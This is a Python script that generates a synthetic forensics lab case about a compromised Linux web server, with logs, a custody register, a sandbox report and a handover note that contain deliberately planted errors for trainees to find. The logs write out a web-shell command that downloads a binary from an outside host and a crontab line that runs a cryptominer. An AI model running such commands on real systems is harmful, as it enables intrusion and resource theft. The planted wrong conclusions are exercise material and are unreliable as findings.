#!/usr/bin/env python3
"""Build the case package IR-2026-131 (Linux web server SHOP02) for lab 03-10. Deterministic, synthetic, inert.

CASE/evidence/  E01-nginx-access.log  (server local time, +04:00)
                E02-auth.log          (UTC, syslog format)
                E03-audit.log         (auditd, epoch seconds)
                E04-kthreadd2.bin     (inert placeholder for the dropped binary)
                E05-www-data.crontab
CASE/custody.csv            intake register (one entry planted wrong)
CASE/sandbox-report.json    report the malware team sent (check which file it describes)
CASE/handover.md            previous analyst's conclusions
Usage: python3 build_case.py CASE_DIR
"""
from __future__ import annotations

import hashlib
import json
import sys
from pathlib import Path

E01 = """10.20.10.31 - - [14/Dec/2026:10:58:02 +0400] "GET /catalog HTTP/1.1" 200 5120 "-" "Mozilla/5.0"
198.51.100.77 - - [14/Dec/2026:11:02:15 +0400] "GET /admin/upload.php HTTP/1.1" 200 812 "-" "python-requests/2.32"
198.51.100.77 - - [14/Dec/2026:11:02:19 +0400] "POST /admin/upload.php HTTP/1.1" 200 64 "-" "python-requests/2.32"
198.51.100.77 - - [14/Dec/2026:11:02:25 +0400] "GET /uploads/thumb_1734.php?c=id HTTP/1.1" 200 54 "-" "python-requests/2.32"
198.51.100.77 - - [14/Dec/2026:11:03:01 +0400] "GET /uploads/thumb_1734.php?c=curl%20-s%20http%3A%2F%2F203.0.113.140%2Fk%20-o%20%2Ftmp%2F.ICE-unix%2F.x%2Fkthreadd2 HTTP/1.1" 200 0 "-" "python-requests/2.32"
198.51.100.77 - - [14/Dec/2026:11:03:20 +0400] "GET /uploads/thumb_1734.php?c=crontab%20%2Ftmp%2Fc HTTP/1.1" 200 0 "-" "python-requests/2.32"
10.20.10.31 - - [14/Dec/2026:11:10:44 +0400] "GET /catalog HTTP/1.1" 200 5120 "-" "Mozilla/5.0"
"""
E02 = """Dec 14 06:40:10 shop02 sshd[2201]: Accepted publickey for deploy from 10.20.99.15 port 50110 ssh2: ED25519 SHA256:LabOnlyDeployKey000000000000000000000000000
Dec 14 06:41:30 shop02 sudo:   deploy : TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/systemctl reload nginx
Dec 14 07:20:05 shop02 sudo: pam_unix(sudo:auth): authentication failure; logname= uid=33 euid=0 tty= ruser=www-data rhost=  user=www-data
Dec 14 07:20:09 shop02 sudo:   www-data : user NOT in sudoers ; TTY=unknown ; PWD=/var/www/html/uploads ; USER=root ; COMMAND=/bin/bash
"""
# epoch for 2026-12-14T07:02:25Z = 1797231745
E03 = """type=SYSCALL msg=audit(1797231745.120:9101): arch=c000003e syscall=59 success=yes exit=0 ppid=731 pid=4410 auid=4294967295 uid=33 gid=33 comm="sh" exe="/usr/bin/dash" key="exec"
type=EXECVE msg=audit(1797231745.120:9101): argc=3 a0="sh" a1="-c" a2="id"
type=SYSCALL msg=audit(1797231781.400:9107): arch=c000003e syscall=59 success=yes exit=0 ppid=4412 pid=4413 auid=4294967295 uid=33 gid=33 comm="curl" exe="/usr/bin/curl" key="exec"
type=EXECVE msg=audit(1797231781.400:9107): argc=5 a0="curl" a1="-s" a2="http://203.0.113.140/k" a3="-o" a4="/tmp/.ICE-unix/.x/kthreadd2"
type=SYSCALL msg=audit(1797231800.050:9112): arch=c000003e syscall=59 success=yes exit=0 ppid=4420 pid=4421 auid=4294967295 uid=33 gid=33 comm="crontab" exe="/usr/bin/crontab" key="exec"
type=EXECVE msg=audit(1797231800.050:9112): argc=2 a0="crontab" a1="/tmp/c"
type=SYSCALL msg=audit(1797232205.900:9140): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=4502 auid=4294967295 uid=33 gid=33 comm="kthreadd2" exe="/tmp/.ICE-unix/.x/kthreadd2" key="exec"
type=EXECVE msg=audit(1797232205.900:9140): argc=3 a0="[kthreadd2]" a1="--pool" a2="203.0.113.141:3333"
type=SYSCALL msg=audit(1797232209.100:9141): arch=c000003e syscall=42 success=yes exit=0 ppid=1 pid=4502 auid=4294967295 uid=33 gid=33 comm="kthreadd2" exe="/tmp/.ICE-unix/.x/kthreadd2" key="net"
type=SOCKADDR msg=audit(1797232209.100:9141): saddr=02000D05CB00718D0000000000000000
"""
E04 = b"LAB PLACEHOLDER for the dropped binary kthreadd2 (inert). Family string: LabMiner-2.4 pool=203.0.113.141:3333\n"
E05 = "*/10 * * * * /tmp/.ICE-unix/.x/kthreadd2 --pool 203.0.113.141:3333 >/dev/null 2>&1\n"


def main() -> None:
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    c = Path(sys.argv[1])
    (c / "evidence").mkdir(parents=True, exist_ok=True)
    files = {"E01-nginx-access.log": E01.encode(), "E02-auth.log": E02.encode(), "E03-audit.log": E03.encode(),
             "E04-kthreadd2.bin": E04, "E05-www-data.crontab": E05.encode()}
    rows = ["item,file,sha256,collected_utc,collected_by,source,transfers"]
    for i, (name, data) in enumerate(files.items()):
        (c / "evidence" / name).write_bytes(data)
        digest = hashlib.sha256(data).hexdigest()
        if name.startswith("E03"):
            digest = hashlib.sha256(data + b"\n").hexdigest()   # planted: register hash taken from a different copy
        transfers = "" if name.startswith("E04") else "analyst-a->analyst-b 2026-12-14T13:00Z"
        rows.append(f"{name[:3]},{name},{digest},2026-12-14T12:{10 + i:02d}Z,analyst-a,shop02:{name[4:]},{transfers}")
    (c / "custody.csv").write_text("\n".join(rows) + "\n")
    other = E04.replace(b"2.4", b"2.3")
    rep = {"report_format": "lab-sandbox/1", "analysis": {"id": "LSB-2026-1214-0044", "duration_s": 300,
           "environment": {"os": "Ubuntu 22.04 x64", "network": "simulated Internet"}},
           "target": {"filename": "kthreadd2", "md5": hashlib.md5(other).hexdigest(), "sha256": hashlib.sha256(other).hexdigest()},  # noqa: S324
           "verdict": {"classification": "malicious", "family_guess": "LabMiner 2.3 (cryptominer)"},
           "events": [{"type": "process", "detail": "renames itself to [kthreadd2] to mimic a kernel thread"},
                      {"type": "file", "detail": "writes /tmp/.ICE-unix/.x/config.json"},
                      {"type": "persistence", "detail": "installs user crontab every 10 minutes"}],
           "network": {"tcp": [{"dst": "203.0.113.141", "port": 3333, "protocol": "stratum mining"}],
                       "dns": [], "http": [{"method": "GET", "url": "hxxp://203.0.113[.]140/k", "status": 200}]},
           "mitre_attack": ["T1496", "T1036.004", "T1053.003", "T1105"]}
    (c / "sandbox-report.json").write_text(json.dumps(rep, indent=2) + "\n")
    (c / "handover.md").write_text(
        "# Handover IR-2026-131 (previous analyst) - verify every point\n\n"
        "1. Timeline: miner started 07:10 UTC, web shell uploaded 11:02 - so the shell came **after** the miner; entry was SSH.\n"
        "2. The deploy account logged in at 06:40 just before - **deploy is the attacker**; disable it.\n"
        "3. Sandbox confirms our binary (LabMiner 2.3).\n"
        "4. Attribution: the string 'LabMiner' means actor **LAB-CRANE** (they used LabMiner in 2025). High confidence.\n"
        "5. Evidence: all five items hashed and in custody.\n")
    print(f"case IR-2026-131 built in {c}")


if __name__ == "__main__":
    main()
